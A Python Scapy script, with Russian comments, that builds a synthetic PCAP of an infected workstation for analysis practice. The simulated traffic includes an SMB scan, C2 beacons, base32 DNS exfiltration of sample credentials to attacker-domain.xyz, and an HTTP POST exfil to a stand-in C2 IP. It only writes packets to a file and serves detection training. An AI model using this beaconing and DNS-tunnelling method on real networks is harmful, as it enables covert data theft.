"""
Генерация синтетического "скомпрометированного" PCAP.
Сценарий: рабочая станция 192.168.1.100 заражена, в трафике:
  - SMB port scan внутренней сети (T1046)
  - C2 beacon на 185.220.101.42:443 каждые ~60 сек (T1071.001)
  - DNS-эксфильтрация через attacker-domain.xyz (T1071.004)
  - HTTP POST exfil на 91.243.85.117:8080 (T1041)
  - легитимный шум для маскировки
"""

from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap
# TLS не используем — для демонстрации beacon достаточно TCP+Raw payload
import random
import base64
import time

random.seed(42)  # воспроизводимость

OUTPUT = r"C:\Users\nurla\infected_capture.pcap"

# ============================================================
# Параметры сценария
# ============================================================
COMPROMISED = "192.168.1.100"   # заражённый хост
COMPROMISED_MAC = "aa:bb:cc:11:22:33"
GATEWAY = "192.168.1.1"
GATEWAY_MAC = "aa:bb:cc:99:88:77"

# C2
C2_BEACON_IP = "185.220.101.42"   # подставной Cobalt Strike IP
C2_BEACON_PORT = 443
C2_EXFIL_IP = "91.243.85.117"     # второй C2 для POST-exfil
C2_EXFIL_PORT = 8080

# DNS exfil
NS_RESOLVER = "8.8.8.8"
EXFIL_DOMAIN = "exfil.attacker-domain.xyz"

# ============================================================
# Счётчик времени (виртуальные часы, чтобы сценарий был компактным)
# ============================================================
class Timeline:
    def __init__(self):
        self.t = 1735689600.0  # условный epoch (2025-01-01 00:00:00 UTC)
    def advance(self, secs):
        self.t += secs
    def now(self):
        return self.t

TL = Timeline()

def stamp(pkt):
    """Привязать виртуальное время к пакету для wrpcap."""
    pkt.time = TL.now()
    return pkt

# ============================================================
# Утилиты для построения пакетов
# ============================================================
def eth_ip(payload, src=COMPROMISED, dst=None):
    """Обёртка: Ethernet + IP."""
    if dst is None:
        dst = GATEWAY
    return Ether(src=COMPROMISED_MAC, dst=GATEWAY_MAC) / IP(src=src, dst=dst, ttl=64) / payload

# ============================================================
# ФАЗА 1: SMB port scan по внутренней сети (T1046)
# ============================================================
print("[*] Генерация SMB port scan...")
packets = []
TL.advance(5)

# Сканируем 192.168.1.1-30 по портам 139, 445, 3389, 80
scan_targets = [(f"192.168.1.{i}", p) for i in range(1, 31) for p in [139, 445]]
random.shuffle(scan_targets)
for target_ip, port in scan_targets:
    pkt = stamp(eth_ip(
        TCP(sport=random.randint(49152, 65535), dport=port, flags="S", seq=random.randint(1000, 99999)),
        src=COMPROMISED, dst=target_ip
    ))
    packets.append(pkt)
    TL.advance(0.01)
    # SYN-ACK от живых хостов (несколько откликнулись)
    if random.random() < 0.3 and port == 445:
        sa = stamp(eth_ip(
            TCP(sport=port, dport=pkt[TCP].sport, flags="SA", seq=random.randint(1000, 99999), ack=pkt[TCP].seq + 1),
            src=target_ip, dst=COMPROMISED
        ))
        packets.append(sa)
        TL.advance(0.005)

# ============================================================
# ФАЗА 2: C2 beacon каждые ~60 сек (T1071.001)
# ============================================================
print("[*] Генерация C2 beacon (10 маяков за 10 минут)...")
TL.advance(30)
CS_UA = b"Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)"

for i in range(10):
    # Клиент -> C2: ClientHello (TCP SYN + первая data)
    pkt1 = stamp(eth_ip(
        TCP(sport=random.randint(49152, 60000), dport=C2_BEACON_PORT, flags="S",
            seq=1000 + i * 100, window=8192),
        dst=C2_BEACON_IP
    ))
    packets.append(pkt1)

    # C2 -> клиент: SYN-ACK
    pkt2 = stamp(Ether(src=GATEWAY_MAC, dst=COMPROMISED_MAC) /
                 IP(src=C2_BEACON_IP, dst=COMPROMISED, ttl=54) /
                 TCP(sport=C2_BEACON_PORT, dport=pkt1[TCP].sport, flags="SA",
                     seq=pkt1[TCP].seq + 1, ack=pkt1[TCP].seq + 1))
    packets.append(pkt2)

    # Данные beacon (маленький GET с характерным UA)
    beacon_path = f"/updates/v{i}.bin"
    pkt3 = stamp(eth_ip(
        TCP(sport=pkt1[TCP].sport, dport=C2_BEACON_PORT, flags="PA",
            seq=pkt1[TCP].seq + 1, ack=pkt2[TCP].seq + 1) /
        Raw(load=(f"GET {beacon_path} HTTP/1.1\r\n"
                  f"Host: malicious-c2.example.com\r\n"
                  f"User-Agent: {CS_UA.decode()}\r\n"
                  f"Cookie: __cfduid=abcdef123456\r\n"
                  f"X-Id: {random.randint(10000, 99999)}\r\n"
                  f"\r\n").encode()),
        dst=C2_BEACON_IP
    ))
    packets.append(pkt3)

    # C2 -> клиент: ACK + response
    pkt4 = stamp(Ether(src=GATEWAY_MAC, dst=COMPROMISED_MAC) /
                 IP(src=C2_BEACON_IP, dst=COMPROMISED, ttl=54) /
                 TCP(sport=C2_BEACON_PORT, dport=pkt1[TCP].sport, flags="PA",
                     seq=pkt2[TCP].seq + 1, ack=pkt3[TCP].seq + len(beacon_path) + 200) /
                 Raw(load=b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\r\n" + b"\x00" * 32))
    packets.append(pkt4)

    # Следующий маяк через ~60 сек ± 5 сек jitter
    TL.advance(60 + random.uniform(-5, 5))

# ============================================================
# ФАЗА 3: DNS exfiltration (T1071.004)
# ============================================================
print("[*] Генерация DNS exfiltration...")
TL.advance(15)

# Симулируем "украденные" данные, которые эксфильтруются по частям через DNS
stolen_data = [
    b"admin:Passw0rd123!",
    b"\\\\fileserver\\share\\HR\\salary_2025.xlsx",
    b"AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE",
    b"ssh-rsa AAAA...root@prod-db-01",
    b"customer_db_export_part_1_of_3",
]
# Кодируем в base32 (как делают реальные тулзы: dnscat2, iodine)
for chunk in stolen_data:
    encoded = base64.b32encode(chunk).decode().rstrip("=").lower()
    # Режем на поддомены (макс длина метки 63, обычно 30-50 для надежности)
    chunk_size = 40
    for j in range(0, len(encoded), chunk_size):
        sub = encoded[j:j+chunk_size]
        qname = f"{sub}.{EXFIL_DOMAIN}"
        # DNS query
        dns_pkt = stamp(Ether(src=COMPROMISED_MAC, dst=GATEWAY_MAC) /
                         IP(src=COMPROMISED, dst=NS_RESOLVER, ttl=64) /
                         UDP(sport=random.randint(49152, 65535), dport=53) /
                         DNS(rd=1, qd=DNSQR(qname=qname, qtype="A")))
        packets.append(dns_pkt)
        TL.advance(0.5)
        # DNS response с минимальным A
        dns_resp = stamp(Ether(src=GATEWAY_MAC, dst=COMPROMISED_MAC) /
                         IP(src=NS_RESOLVER, dst=COMPROMISED, ttl=64) /
                         UDP(sport=53, dport=dns_pkt[UDP].sport) /
                         DNS(id=dns_pkt[DNS].id, qr=1, qd=DNSQR(qname=qname, qtype="A"),
                             an=DNSRR(rrname=qname, rdata="1.2.3.4", ttl=60)))
        packets.append(dns_resp)
        TL.advance(0.3)
    TL.advance(8)  # пауза между "чанками"

# ============================================================
# ФАЗА 4: HTTP POST exfiltration (T1041)
# ============================================================
print("[*] Генерация HTTP POST exfiltration...")
TL.advance(20)

# Большой base64-encoded блоб данных, отправляется одним POST
big_blob = base64.b64encode(b"FAKE_LOOKING_DATA" * 1000).decode()
http_post = (f"POST /upload.php HTTP/1.1\r\n"
             f"Host: 91.243.85.117:8080\r\n"
             f"User-Agent: python-requests/2.31.0\r\n"
             f"Content-Type: application/octet-stream\r\n"
             f"Content-Length: {len(big_blob)}\r\n"
             f"\r\n{big_blob}").encode()

pkt = stamp(eth_ip(
    TCP(sport=50200, dport=C2_EXFIL_PORT, flags="PA", seq=5000, ack=1) /
    Raw(load=http_post[:1500]),  # только начало для компактности
    dst=C2_EXFIL_IP
))
packets.append(pkt)
TL.advance(2)

# ACK от сервера
pkt_ack = stamp(Ether(src=GATEWAY_MAC, dst=COMPROMISED_MAC) /
                IP(src=C2_EXFIL_IP, dst=COMPROMISED, ttl=51) /
                TCP(sport=C2_EXFIL_PORT, dport=50200, flags="A", seq=1, ack=5000 + len(http_post)) /
                Raw(load=b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"))
packets.append(pkt_ack)

# ============================================================
# ФАЗА 5: Легитимный шум (маскировка)
# ============================================================
print("[*] Генерация легитимного шума...")
TL.advance(30)

legit_dns = ["microsoft.com", "windowsupdate.com", "google.com",
             "office365.com", "github.com", "cdn.jsdelivr.net"]
for _ in range(15):
    domain = random.choice(legit_dns)
    q = stamp(Ether(src=COMPROMISED_MAC, dst=GATEWAY_MAC) /
              IP(src=COMPROMISED, dst=NS_RESOLVER, ttl=64) /
              UDP(sport=random.randint(49152, 65535), dport=53) /
              DNS(rd=1, qd=DNSQR(qname=domain, qtype="A")))
    packets.append(q)
    TL.advance(random.uniform(0.5, 3))

# HTTP GET к legit сайту
http_get = stamp(eth_ip(
    TCP(sport=50100, dport=80, flags="PA", seq=100, ack=1) /
    Raw(load=b"GET / HTTP/1.1\r\nHost: microsoft.com\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n\r\n"),
    dst="13.107.42.14"
))
packets.append(http_get)
TL.advance(2)

# ============================================================
# Запись в файл
# ============================================================
print(f"[*] Всего пакетов: {len(packets)}")
print(f"[*] Временной диапазон: {packets[0].time} -> {packets[-1].time}")
print(f"[*] Длительность сценария: {(packets[-1].time - packets[0].time) / 60:.1f} минут")

wrpcap(OUTPUT, packets)
print(f"[+] Записано: {OUTPUT}")